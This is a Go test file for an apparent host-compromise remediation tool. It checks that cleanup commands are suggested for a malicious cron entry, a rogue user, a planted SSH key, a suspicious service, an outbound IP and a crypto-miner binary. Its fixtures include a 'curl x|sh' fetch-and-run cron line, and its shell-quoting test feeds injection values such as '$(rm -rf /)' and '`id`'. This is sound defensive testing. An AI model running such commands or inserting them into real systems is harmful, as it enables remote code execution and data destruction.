package fix

import (
	"os/exec"
	"strings"
	"testing"

	"github.com/DhruvP2205/ghostline/internal/model"
)

func TestSuggest(t *testing.T) {
	none := func(string) (model.Entity, bool) { return model.Entity{}, false }
	app := model.Entity{Key: "app:x", Kind: model.KindApp, PIDs: []int{42}, Attrs: map[string]string{"exe": "/tmp/.x/miner"}}
	lookup := func(k string) (model.Entity, bool) { return app, k == "app:x" }
	cases := []struct {
		e    model.Entity
		want []string
	}{
		{model.Entity{Kind: model.KindCron, Attrs: map[string]string{"file": "/var/spool/cron/crontabs/dj", "user": "dj", "line": "* * * * * curl x|sh"}},
			[]string{"crontab -u dj -l | grep -vxF '* * * * * curl x|sh' | crontab -u dj -"}},
		{model.Entity{Kind: model.KindCron, Attrs: map[string]string{"file": "/etc/cron.d/sysupdate", "user": "root", "line": "* * * * * root /tmp/x"}},
			[]string{"grep -vxF '* * * * * root /tmp/x' /root/etc_cron.d_sysupdate.bak > /etc/cron.d/sysupdate"}},
		{model.Entity{Kind: model.KindUser, Attrs: map[string]string{"name": "toor"}}, []string{"usermod -L -e 1 toor", "userdel -r toor"}},
		{model.Entity{Kind: model.KindSSHKey, Attrs: map[string]string{"file": "/root/.ssh/authorized_keys", "line": "ssh-ed25519 AAAAblob evil@x"}},
			[]string{"grep -vF AAAAblob /root/.ssh/authorized_keys.bak > /root/.ssh/authorized_keys"}},
		{model.Entity{Kind: model.KindService, Attrs: map[string]string{"unit": "evil.service"}}, []string{"systemctl disable --now evil.service"}},
		{model.Entity{Kind: model.KindOutbound, App: "app:x", Attrs: map[string]string{"ip": "198.51.100.66"}}, []string{"iptables -I OUTPUT -d 198.51.100.66 -j REJECT", "kill 42"}},
		{app, []string{"kill 42", "rm -f /tmp/.x/miner"}},
		{model.Entity{Kind: model.KindContainer, Attrs: map[string]string{"container": "web"}}, []string{"docker stop web"}},
	}
	for _, c := range cases {
		f := Suggest("new", c.e, lookup)
		if f == nil {
			t.Errorf("no fix for %s", c.e.Kind)
			continue
		}
		all := strings.Join(f.Commands, "\n")
		for _, w := range c.want {
			if !strings.Contains(all, w) {
				t.Errorf("%s fix missing %q:\n%s", c.e.Kind, w, all)
			}
		}
	}
	if Suggest("new", model.Entity{Kind: model.KindEdge}, none) != nil {
		t.Errorf("internal edges have no generic fix")
	}
}

func TestShellQuoting(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("no sh")
	}
	for _, s := range []string{"plain", "it's", "a b", "$(rm -rf /)", "`id`", "x;y", ""} {
		out, err := exec.Command("sh", "-c", "printf %s "+shq(s)).Output()
		if err != nil || string(out) != s {
			t.Errorf("shq(%q) round trip = %q, %v", s, out, err)
		}
	}
}
